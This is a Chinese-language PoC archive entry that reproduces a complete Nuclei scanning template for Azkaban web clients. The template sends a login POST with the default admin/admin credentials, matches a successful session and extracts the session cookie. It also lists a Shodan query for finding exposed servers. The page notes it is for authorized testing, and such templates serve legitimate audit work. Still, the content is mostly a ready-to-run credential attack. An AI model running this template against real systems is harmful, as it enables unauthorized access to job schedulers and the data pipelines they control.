---
title: 'azkaban-default-login: Azkaban Web Client Default Credential'
cve: ''
severity: 高危
type: ''
vendor: azkaban_project
product: Azkaban
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/azkaban/azkaban-default-login.yaml
biupoc_url: https://poc.biu.life/ti/imZqLqA3LOMI1_cMQR4fQlAq5g8Z1dGQXiu7xjbkES3E4kyP3EXin28pTy-f4BVsAfWRWA2x70_mqjmNbRBzoxWh3GFToGQ1Y2M
references:
- https://s4e.io/tools/azkaban-web-client-default-login-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/azkaban-default-login.yaml
- https://azkaban.readthedocs.io/en/latest/getStarted.html
- https://azkaban.github.io/azkaban/docs/latest/
- https://github.com/azkaban/azkaban
---

# azkaban-default-login: Azkaban Web Client Default Credential

> 数据来源：[BiuPoC](https://poc.biu.life/ti/imZqLqA3LOMI1_cMQR4fQlAq5g8Z1dGQXiu7xjbkES3E4kyP3EXin28pTy-f4BVsAfWRWA2x70_mqjmNbRBzoxWh3GFToGQ1Y2M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Azkaban
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Azkaban is a batch workflow job scheduler created at LinkedIn to run Hadoop jobs. Default web client credentials were discovered.

## PoC

```yaml
id: azkaban-default-login

info:
  name: Azkaban Web Client Default Credential
  author: pussycat0x
  severity: high
  description: Azkaban is a batch workflow job scheduler created at LinkedIn to run Hadoop jobs.  Default web client credentials were discovered.
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:azkaban_project:azkaban:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.title:"Azkaban Web Client"
    product: azkaban
    vendor: azkaban_project
  tags: default-login,azkaban,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        action=login&username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"session.id"'
          - '"success"'
        condition: and

      - type: word
        words:
          - 'azkaban.browser.session.id'
          - 'application/json'
        condition: and
        part: header

      - type: status
        status:
          - 200

    extractors:
      - type: kval
        kval:
          - azkaban.browser.session.id
# digest: 4a0a00473045022100ff9729c80dfbd89838f95543a2e8ec4ae82980ad52f54126bf3d0b537007d5cf022053f35537e0112a08e555a5769e781e666fc3a47038e1b25082ba854d9ffaf027:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_azkaban-default-login-azkaban-web-client-default-credential.yaml`](../../pocs/2025/2025_azkaban-default-login-azkaban-web-client-default-credential.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/azkaban/azkaban-default-login.yaml
- https://s4e.io/tools/azkaban-web-client-default-login-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/azkaban-default-login.yaml
- https://azkaban.readthedocs.io/en/latest/getStarted.html
- https://azkaban.github.io/azkaban/docs/latest/
- https://github.com/azkaban/azkaban
